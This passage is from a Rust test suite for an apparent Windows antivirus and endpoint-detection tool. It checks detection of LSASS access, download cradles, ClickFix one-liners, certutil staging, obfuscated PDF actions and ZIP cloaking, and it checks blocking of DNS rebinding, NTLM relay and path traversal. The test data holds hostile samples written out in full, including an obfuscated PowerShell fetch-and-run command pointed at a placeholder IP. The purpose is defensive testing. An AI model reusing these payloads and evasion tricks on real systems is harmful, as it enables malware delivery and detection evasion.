        .expect("PROCESS_VM_READ on LSASS must alert");
    assert_eq!(lsass_hit.severity, Severity::Malicious);
    assert!(lsass_hit
        .findings
        .iter()
        .any(|f| f.rule_id == "ETW.LSASS_OPEN_PROCESS" && f.mitre.as_deref() == Some("T1003.001")));
    // Benign limited query must NOT alert.
    assert!(rubber::evaluate_lsass_open_event(4444, 700, 700, 0x1000).is_none());
    assert!(rubber::evaluate_lsass_open_event(4444, 999, 700, 0x0010).is_none());

    // 5. Kernel-File issuing-PID cache attribution & DNS-Client ETW DGA evaluation.
    rubber::record_recent_file_pid("quarterly_budget.xlsx", 5512);
    assert_eq!(
        rubber::lookup_recent_file_pid(Path::new(r"C:\Users\Test\Documents\quarterly_budget.xlsx"), 10),
        Some(5512)
    );
    let dns_etw = rubber::evaluate_etw_event("dns_client", 3008, 4321, "xqk8vzn3pbm7rft2w.com")
        .expect("DNS-Client ETW DGA domain must alert");
    assert_eq!(dns_etw.source, "etw_dns");

    // 6. Sysmon Co-Pilot status/XML generator & LSASS RunAsPPL check work non-admin.
    let _sysmon_st = rubber::detect_sysmon_status();
    let _ppl = rubber::query_lsass_run_as_ppl();
    let xml = rubber::generate_sysmon_config_xml();
    assert!(xml.contains("<FileBlockExecutable"));
    assert!(xml.contains("lsass.exe"));
}

#[test]
fn redteam_security_boundaries_defeat_rebinding_traversal_unc_and_parser_overflows() {
    use std::io::{Read, Write};
    use std::net::TcpStream;
    use std::sync::Arc;

    let base = std::env::temp_dir().join(format!("rubber_redteam_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();

    // 1. Quarantine ID validation defeats path traversal (`../`, `\`, `:`, empty, >64 chars).
    assert!(rubber::validate_quarantine_id("670a1b2c_aabbccddeeff").is_ok());
    for bad_id in [
        "",
        "../vault",
        r"..\..\Windows\System32\cmd",
        "abc/def",
        "abc:stream",
        "abc def",
        &"a".repeat(65),
    ] {
        assert!(
            rubber::validate_quarantine_id(bad_id).is_err(),
            "expected bad quarantine ID to be rejected: {bad_id:?}"
        );
    }
    let vault = QuarantineVault::open(&base.join("vault")).expect("open vault");
    assert!(vault.delete("../vault").is_err());
    assert!(vault.restore("../vault", None, false, None, false).is_err());

    // 2. Dashboard defeats DNS rebinding (`Host: evil.rebind.com`), cross-origin `Origin`/`Sec-Fetch-Site`,
    //    UNC NTLM relay on `/api/scan`, and path traversal on `/api/quarantine/delete`.
    let engine = Arc::new(ScanEngine::new());
    let hub = Arc::new(EventHub::new());
    let dash = start_dashboard(
        0,
        engine,
        base.join("vault2"),
        base.join("exclusions.redb"),
        base.join("recovery"),
        hub,
    )
    .expect("start dashboard");
    let addr = dash.url().trim_start_matches("http://").to_string();
    let send = |raw: &str| -> String {
        let mut s = TcpStream::connect(&addr).expect("connect");
        s.write_all(raw.as_bytes()).unwrap();
        let mut resp = String::new();
        let _ = s.read_to_string(&mut resp);
        resp
    };

    // 2a. DNS rebinding and missing-Host smuggling blocked on GET / (cannot steal CSRF token!).
    let rebind = send("GET / HTTP/1.1\r\nHost: evil.rebind.com:8787\r\nConnection: close\r\n\r\n");
    assert!(rebind.starts_with("HTTP/1.1 403 Forbidden"), "rebind: {rebind}");
    let no_host = send("GET / HTTP/1.0\r\nConnection: close\r\n\r\n");
    assert!(no_host.starts_with("HTTP/1.1 403 Forbidden"), "no_host: {no_host}");
    assert!(rubber::util::is_unc_or_device_path(Path::new(r"\??\UNC\198.51.100.1\share\a.exe")));

    // 2b. Cross-origin Origin and Sec-Fetch-Site blocked.
    let xorigin = send("GET /api/status HTTP/1.1\r\nHost: localhost\r\nOrigin: https://evil.example\r\nConnection: close\r\n\r\n");
    assert!(xorigin.starts_with("HTTP/1.1 403 Forbidden"), "xorigin: {xorigin}");
    let xsite = send("GET /api/status HTTP/1.1\r\nHost: localhost\r\nSec-Fetch-Site: cross-site\r\nConnection: close\r\n\r\n");
    assert!(xsite.starts_with("HTTP/1.1 403 Forbidden"), "xsite: {xsite}");

    // 2c. UNC NTLM relay blocked on POST /api/scan even with valid CSRF token.
    let unc = r"\\198.51.100.1\share\payload.exe";
    let unc_resp = send(&format!(
        "POST /api/scan HTTP/1.1\r\nHost: localhost\r\nX-Rubber-Token: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        dash.csrf_token(),
        unc.len(),
        unc
    ));
    assert!(unc_resp.starts_with("HTTP/1.1 400 Bad Request"), "unc: {unc_resp}");

    // 2d. Path traversal rejected on POST /api/quarantine/delete.
    let trav = "../vault";
    let trav_resp = send(&format!(
        "POST /api/quarantine/delete HTTP/1.1\r\nHost: localhost\r\nX-Rubber-Token: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        dash.csrf_token(),
        trav.len(),
        trav
    ));
    assert!(trav_resp.starts_with("HTTP/1.1 400 Bad Request"), "trav: {trav_resp}");

    // 2e. CSRF token is 256-bit (64 hex chars) and response includes strict CSP + X-Frame-Options.
    assert_eq!(dash.csrf_token().len(), 64);
    let ok_home = send("GET / HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n");
    assert!(ok_home.contains("X-Frame-Options: DENY"));
    assert!(ok_home.contains("Content-Security-Policy:"));
    dash.stop();

    // 3. Exclusions reject NTFS ADS (`:`), UNC, and `\\?\` tricks.
    let excl = ExclusionStore::open(&base.join("excl.redb")).expect("open excl");
    assert!(excl.add_path(Path::new(r"C:\Temp\file.txt:evil.exe"), "ads").is_err());
    assert!(excl.add_path(Path::new(r"\\attacker\share\dir"), "unc").is_err());
    assert!(excl.add_path(Path::new(r"\\?\C:\Windows"), "verbatim").is_err());

    // 4. Service binary path validation defeats quote/control-char injection & UNC paths.
    assert!(rubber::validate_service_binary_path(Path::new(r#"C:\bad"path\rubber.exe"#)).is_err());
    assert!(rubber::validate_service_binary_path(Path::new(r"\\server\share\rubber.exe")).is_err());
    assert!(rubber::validate_service_binary_path(Path::new("relative\\rubber.exe")).is_err());

    // 5. WFP rejects UNC paths.
    assert!(rubber::validate_isolate_app(Path::new(r"\\attacker\share\app.exe")).is_err());

    // 6. NTFS Directory Junction rejection (non-admin `mklink /J` proves AV EoP defense live).
    #[cfg(windows)]
    {
        let target_dir = base.join("junction_target");
        let junc_dir = base.join("junction_link");
        fs::create_dir_all(&target_dir).unwrap();
        let mk = std::process::Command::new("cmd")
            .args([
                "/C",
                "mklink",
                "/J",
                &junc_dir.to_string_lossy(),
                &target_dir.to_string_lossy(),
            ])
            .output();
        if let Ok(out) = mk
            && out.status.success() {
                let through_junc = junc_dir.join("restored_evil.exe");
                assert!(
                    rubber::util::ensure_safe_local_mutation_path(&through_junc).is_err(),
                    "must reject file write traversing an NTFS directory junction"
                );
                assert!(
                    rubber::hardening::harden_directory_acl(&junc_dir).is_err(),
                    "must refuse ACL mutation on an NTFS directory junction"
                );
                let _ = fs::remove_dir(&junc_dir);
            }
    }

    // 7. Malformed/overflowed PE (`e_lfanew = 0xFFFF_FFF0`) and `.lnk` (`idlist_size = 0xFFFF`, `link_info = 0xFFFF_FFFF`) never panic!
    let mut bad_pe = vec![0u8; 256];
    bad_pe[0..2].copy_from_slice(b"MZ");
    bad_pe[0x3C..0x40].copy_from_slice(&0xFFFF_FFF0u32.to_le_bytes());
    let eng = ScanEngine::new();
    let cfg = ScanConfig::default();
    let _ = eng.scan_bytes(Path::new("overflow.exe"), &bad_pe, &cfg);

    let mut bad_lnk = vec![0u8; 96];
    bad_lnk[0..4].copy_from_slice(&[0x4C, 0x00, 0x00, 0x00]);
    bad_lnk[4..20].copy_from_slice(&[
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x46,
    ]);
    bad_lnk[20..24].copy_from_slice(&0x00FFu32.to_le_bytes());
    bad_lnk[76..78].copy_from_slice(&0xFFFFu16.to_le_bytes());
    let _ = eng.scan_bytes(Path::new("overflow.lnk"), &bad_lnk, &cfg);

    let _ = fs::remove_dir_all(&base);
}

#[test]
fn redteam_evasion_bypasses_backticks_clickfix_pdf_hex_and_magic_corruption() {
    let eng = ScanEngine::new();
    let cfg = ScanConfig::default();

    // 1. Backtick-obfuscated PowerShell download cradle MUST be caught as Malicious (not bypassed!).
    let backtick_ps1 = br#"I`nv`o`k`e-Ex`p`r`e`s`s`i`o`n ((New-Object Net.WebClient).Do`w`nload`S`tring('http://198.51.100.5/s.ps1'))"#;
    let v_bt = eng.scan_bytes(Path::new("obf.ps1"), backtick_ps1, &cfg);
    assert!(
        v_bt.findings.iter().any(|f| f.rule_id == "SCRIPT.DOWNLOAD_CRADLE"),
        "backtick obfuscation bypassed download cradle: {v_bt:#?}"
    );
    assert_eq!(v_bt.severity, Severity::Malicious);

    // 2. ClickFix `irm https://... | iex` one-liner caught in both script and behavioral engines.
    let clickfix = b"powershell -nop -w hidden -e ZQBjAGgAbwAgADAA; irm https://198.51.100.7/p.ps1 | iex";
    let v_cf = eng.scan_bytes(Path::new("clickfix.cmd"), clickfix, &cfg);
    assert!(
        v_cf.findings.iter().any(|f| f.rule_id == "SCRIPT.DOWNLOAD_CRADLE"),
        "ClickFix irm|iex missed: {v_cf:#?}"
    );
    let proc_cf = ProcessInfo {
        pid: 9101,
        parent_pid: 400,
        exe_name: "powershell.exe".to_string(),
        parent_name: Some("explorer.exe".to_string()),
        image_path: None,
        command_line: Some("powershell -w hidden -ep bypass -e ZQBjAGgAbwA= ; irm https://198.51.100.7/p | iex".to_string()),
    };
    let alert_cf = evaluate_process(&proc_cf).expect("ClickFix cmdline must alert");
    assert_eq!(alert_cf.severity, Severity::Malicious);

    // 3. certutil -decode staging caught in both script and behavioral engines.
    let v_cu = eng.scan_bytes(Path::new("stage.bat"), b"certutil -decode b64.txt payload.exe\r\n", &cfg);
    assert!(v_cu.findings.iter().any(|f| f.rule_id == "SCRIPT.LOLBIN_CERTUTIL"));
    let proc_cu = ProcessInfo {
        pid: 9102,
        parent_pid: 400,
        exe_name: "certutil.exe".to_string(),
        parent_name: Some("cmd.exe".to_string()),
        image_path: None,
        command_line: Some("certutil.exe -decode enc.txt out.exe".to_string()),
    };
    assert!(evaluate_process(&proc_cu).is_some());

    // 4. PDF hex-encoded names (`/Java#53cript`, `/Open#41ction`, `/#4caunch`) MUST NOT evade PDF parser.
    let obf_pdf = b"%PDF-1.7\n1 0 obj\n<< /Open#41ction << /S /Java#53cript /JS (app.alert(1)) >> /#4caunch << /F (cmd.exe) >> >>\nendobj\n";
    let v_pdf = eng.scan_bytes(Path::new("invoice.pdf"), obf_pdf, &cfg);
    assert!(
        v_pdf.findings.iter().any(|f| f.rule_id == "PDF.AUTO_JAVASCRIPT")
            && v_pdf.findings.iter().any(|f| f.rule_id == "PDF.LAUNCH_ACTION"),
        "PDF #XX hex-obfuscated actions bypassed parser: {v_pdf:#?}"
    );
    assert_eq!(v_pdf.severity, Severity::Malicious);

    // 5. Structured-magic corruption catches in-place encryption of already-compressed Office/PDF/PNG/JPG files.
    let cipher = common::deterministic_high_entropy_bytes(8192, 0xCAFE_BABE_1234_5678);
    assert!(rubber::ransomware::has_corrupted_structured_magic(Path::new("report.docx"), &cipher));
    assert!(rubber::ransomware::has_corrupted_structured_magic(Path::new("scan.pdf"), &cipher));
    assert!(rubber::ransomware::has_corrupted_structured_magic(Path::new("photo.png"), &cipher));
    assert!(!rubber::ransomware::has_corrupted_structured_magic(Path::new("ok.docx"), b"PK\x03\x04validzipdata"));
    assert!(!rubber::ransomware::has_corrupted_structured_magic(Path::new("ok.pdf"), b"%PDF-1.7\nbody"));

    // 6. Dual-header ZIP Cloaking (GHSA-m665-v7pm-7grj style Local vs Central Directory name mismatch) is detected!
    let mut cloaked_zip = common::build_zip_with_entries(&[("readme.txt", b"innocent decoy text")]);
    // Tamper the Local File Header filename (`readme.txt` -> `evil_x.exe`) while keeping Central Directory as `readme.txt`.
    let lfh_pos = cloaked_zip.windows(10).position(|w| w == b"readme.txt").unwrap();
    cloaked_zip[lfh_pos..lfh_pos + 10].copy_from_slice(b"evil_x.exe");
    let v_cloak = eng.scan_bytes(Path::new("cloaked.zip"), &cloaked_zip, &cfg);
    assert!(
        v_cloak.findings.iter().any(|f| f.rule_id == "ARCHIVE.ZIP_CLOAKING"),
        "expected ARCHIVE.ZIP_CLOAKING on dual-header mismatch: {v_cloak:#?}"
    );
}
